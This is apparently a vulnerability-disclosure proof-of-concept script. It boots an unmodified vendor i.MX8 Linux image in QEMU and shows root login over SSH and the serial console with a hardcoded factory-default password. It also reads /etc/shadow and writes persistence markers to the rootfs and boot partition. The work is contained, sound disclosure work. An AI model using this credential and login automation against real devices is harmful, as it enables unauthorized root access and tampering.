#!/usr/bin/env python3
"""B12-20 full-system emulation PoC: default root password on the unmodified vendor image.

Boots the vendor Linux 5.10.9 kernel + the untouched ext4 rootfs (snapshot=on, nothing is
written back) on qemu-system-aarch64 -M imx8mp-evk with the board-adapted DTB, then
  1. captures the dropbear SSH banner through the host-forwarded port,
  2. logs in over SSH as root with the factory-default password,
  3. control run: the same login with a wrong password must be rejected,
  4. shows the persistent write surface from the SSH session (rootfs + boot partition),
  5. logs in on the serial console (vendor busybox getty/login) with the same credentials.

Standard library only; run with `python -I`. No guest file is modified in place.
Usage: python3 -I run_ssh_poc.py --work <report_dir>/_work --out <report_dir>/_work/run
"""
import argparse
import datetime as dt
import json
import os
import shlex
import socket
import subprocess as sp
import sys
import time
from pathlib import Path

GUEST_IP = "10.0.2.15"  # QEMU user-mode slirp DHCP lease of the emulated board


def now():
    return dt.datetime.now().astimezone().isoformat(timespec="seconds")


class Serial:
    """Second UART of the guest, attached to QEMU stdin/stdout pipes (short path, no socket)."""

    def __init__(self, proc, log):
        self.proc = proc
        os.set_blocking(proc.stdout.fileno(), False)
        self.buf = bytearray()
        self.log = open(log, "wb")

    def pump(self):
        try:
            while True:
                data = os.read(self.proc.stdout.fileno(), 65536)
                if not data:
                    return
                self.buf += data
                self.log.write(data)
                self.log.flush()
        except BlockingIOError:
            pass

    def wait(self, needle, timeout, start=0):
        needle = needle.encode()
        deadline = time.monotonic() + timeout
        while True:
            idx = self.buf.find(needle, start)
            if idx >= 0:
                return idx
            if time.monotonic() > deadline:
                raise TimeoutError(f"serial: did not see {needle!r} within {timeout}s")
            self.pump()
            time.sleep(0.1)

    def send(self, text):
        self.proc.stdin.write(text.encode())
        self.proc.stdin.flush()


def free_port():
    with socket.socket() as s:
        s.bind(("127.0.0.1", 0))
        return s.getsockname()[1]


def banner(port, timeout=240):
    """Wait for the SSH identification line of the guest's dropbear."""
    deadline = time.monotonic() + timeout
    while time.monotonic() < deadline:
        try:
            with socket.create_connection(("127.0.0.1", port), timeout=10) as s:
                s.settimeout(30)
                data = s.recv(256)
            if data.startswith(b"SSH-"):
                return data.split(b"\r\n")[0].decode(errors="replace").strip()
        except OSError:
            pass
        time.sleep(1)
    raise TimeoutError("no SSH banner from the guest")


def ssh(askpass, port, command, timeout=240):
    env = dict(os.environ, SSH_ASKPASS=askpass, SSH_ASKPASS_REQUIRE="force", DISPLAY="poc:0")
    env.pop("SSH_CONNECTION", None)
    argv = [
        "ssh", "-p", str(port),
        "-o", "StrictHostKeyChecking=no", "-o", "UserKnownHostsFile=/dev/null",
        "-o", "GlobalKnownHostsFile=/dev/null", "-o", "LogLevel=INFO",
        "-o", "PreferredAuthentications=password,keyboard-interactive",
        "-o", "PubkeyAuthentication=no", "-o", "ConnectTimeout=30",
        f"root@127.0.0.1", "--", command,
    ]
    at = now()
    try:
        p = sp.run(argv, stdin=sp.DEVNULL, stdout=sp.PIPE, stderr=sp.STDOUT,
                   env=env, start_new_session=True, timeout=timeout)
        return {"time": at, "command": shlex.join(argv), "askpass": askpass,
                "exit": p.returncode, "output": p.stdout.decode(errors="replace")}
    except sp.TimeoutExpired as exc:
        out = (exc.stdout or b"").decode(errors="replace") if hasattr(exc, "stdout") else ""
        return {"time": at, "command": shlex.join(argv), "askpass": askpass, "exit": "timeout",
                "output": out}


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--work", required=True, help="scratch dir holding boot/Image, evk.dtb, evk.img")
    ap.add_argument("--out", required=True, help="directory for logs")
    ap.add_argument("--poc-dir", default=str(Path(__file__).resolve().parent))
    a = ap.parse_args()
    work, out, poc = Path(a.work), Path(a.out), Path(a.poc_dir)
    out.mkdir(parents=True, exist_ok=True)
    port = free_port()
    pidfile = work / "vm.pid"
    if pidfile.exists():
        pidfile.unlink()
    cmd = [
        "qemu-system-aarch64", "-M", "imx8mp-evk", "-accel", "tcg", "-smp", "4", "-m", "3G",
        "-nodefaults", "-display", "none", "-monitor", "none", "-no-reboot",
        "-serial", "null", "-serial", "stdio",
        "-kernel", str(work / "boot/Image"), "-dtb", str(work / "evk.dtb"),
        "-append", "console=ttymxc1,115200 earlycon root=/dev/mmcblk2p2 rootwait rw "
                   "rootfstype=ext4 loglevel=7 panic=0",
        "-drive", f"file={work / 'evk.img'},if=sd,bus=2,format=raw,id=mmcblk2,snapshot=on",
        "-nic", f"user,model=imx.enet,restrict=on,mac=52:54:00:12:34:56,"
                f"hostfwd=tcp:127.0.0.1:{port}-{GUEST_IP}:22",
        "-pidfile", str(pidfile),
    ]
    (out / "qemu-command.txt").write_text(shlex.join(cmd) + "\n")
    rec = {"started": now(), "host_ssh_port": port, "steps": []}

    def save():
        (out / "run.json").write_text(json.dumps(rec, indent=2) + "\n")

    def step(name, **kw):
        kw.update(name=name, at=now())
        rec["steps"].append(kw)
        save()
        print(f"[{kw['at']}] {name}: exit={kw.get('exit')}", flush=True)

    ser = None
    with open(out / "qemu.stderr", "wb") as err:
        p = sp.Popen(cmd, stdin=sp.PIPE, stdout=sp.PIPE, stderr=err)
        t0 = time.monotonic()
        rec["qemu_pid"] = p.pid
        save()
        try:
            ser = Serial(p, out / "console.log")
            ser.wait("buildroot login:", 150)
            rec["login_prompt_after_s"] = round(time.monotonic() - t0, 2)
            rec["ssh_banner"] = banner(port)
            rec["banner_after_s"] = round(time.monotonic() - t0, 2)
            save()
            print(f"guest up in {rec['login_prompt_after_s']}s, banner: {rec['ssh_banner']}", flush=True)

            good = ("echo '--- PoC: SSH login as root with factory-default password ---'; "
                    "whoami; id; uname -a; "
                    "head -1 /etc/shadow; grep -E '^(PRETTY_NAME|VERSION_ID)=' /usr/lib/os-release; "
                    "ps | grep -E '[d]ropbear|[g]etty'; netstat -lnt | grep ':22 '; "
                    "grep ' / ' /proc/mounts")
            r = ssh(str(poc / "askpass_good.sh"), port, good)
            (out / "ssh_default_password.log").write_text(
                f"$ SSH_ASKPASS=askpass_good.sh {r['command']}\n{r['output']}\n[ssh exit={r['exit']}]\n")
            step("ssh_default_password", exit=r["exit"], ok=r["exit"] == 0 and "uid=0(root)" in r["output"])

            wrong = "id"
            r = ssh(str(poc / "askpass_bad.sh"), port, wrong, timeout=120)
            (out / "ssh_wrong_password.log").write_text(
                f"$ SSH_ASKPASS=askpass_bad.sh {r['command']}\n{r['output']}\n[ssh exit={r['exit']}]\n")
            step("ssh_wrong_password_control", exit=r["exit"],
                 ok=r["exit"] != 0 and "denied" in r["output"].lower() and "uid=0" not in r["output"])

            persist = ("echo '--- PoC: persistent write surface from the SSH session ---'; "
                       "touch /root/.poc_b12_20 && echo marker > /etc/poc_b12_20 && "
                       "ls -la /root/.poc_b12_20 /etc/poc_b12_20; "
                       "mkdir -p /mnt/boot && mount -t vfat /dev/mmcblk2p1 /mnt/boot && "
                       "touch /mnt/boot/POC_MARKER && ls -la /mnt/boot")
            r = ssh(str(poc / "askpass_good.sh"), port, persist)
            (out / "ssh_persistent_write.log").write_text(
                f"$ SSH_ASKPASS=askpass_good.sh {r['command']}\n{r['output']}\n[ssh exit={r['exit']}]\n")
            step("ssh_persistent_write", exit=r["exit"],
                 ok=r["exit"] == 0 and "POC_MARKER" in r["output"])

            # Serial console: vendor getty -> busybox login, unmodified.
            mark = len(ser.buf)
            ser.send("root\n")
            ser.wait("Password:", 30, mark)
            ser.send("olimex\n")
            ser.wait("# ", 60)
            ser.send("id; echo 'SERIAL_LOGIN_OK uid='$(id -u)\n")
            ser.wait("SERIAL_LOGIN_OK uid=0", 60)
            time.sleep(1)
            ser.pump()
            (out / "serial_login.log").write_bytes(bytes(ser.buf[mark:]))
            step("serial_console_login", exit=0, ok=True)
            ser.send("poweroff\n")
            try:
                p.wait(timeout=90)
            except sp.TimeoutExpired:
                pass
        except Exception as exc:  # keep whatever was captured
            rec["error"] = f"{type(exc).__name__}: {exc}"
            print("ERROR", rec["error"], flush=True)
        finally:
            if ser is not None:
                ser.pump()
                ser.log.close()
            if p.poll() is None:
                p.terminate()
                try:
                    p.wait(timeout=10)
                except sp.TimeoutExpired:
                    p.kill()
                    p.wait()
            rec["qemu_exit"] = p.returncode
            rec["ended"] = now()
            save()
    print(json.dumps({k: rec[k] for k in ("login_prompt_after_s", "banner_after_s", "ssh_banner",
                                           "qemu_exit", "error") if k in rec}, indent=2))
    ok = all(s["ok"] for s in rec["steps"]) and "error" not in rec
    print("ALL_STEPS_OK" if ok else "SOME_STEPS_FAILED")
    return 0 if ok else 1


if __name__ == "__main__":
    sys.exit(main())
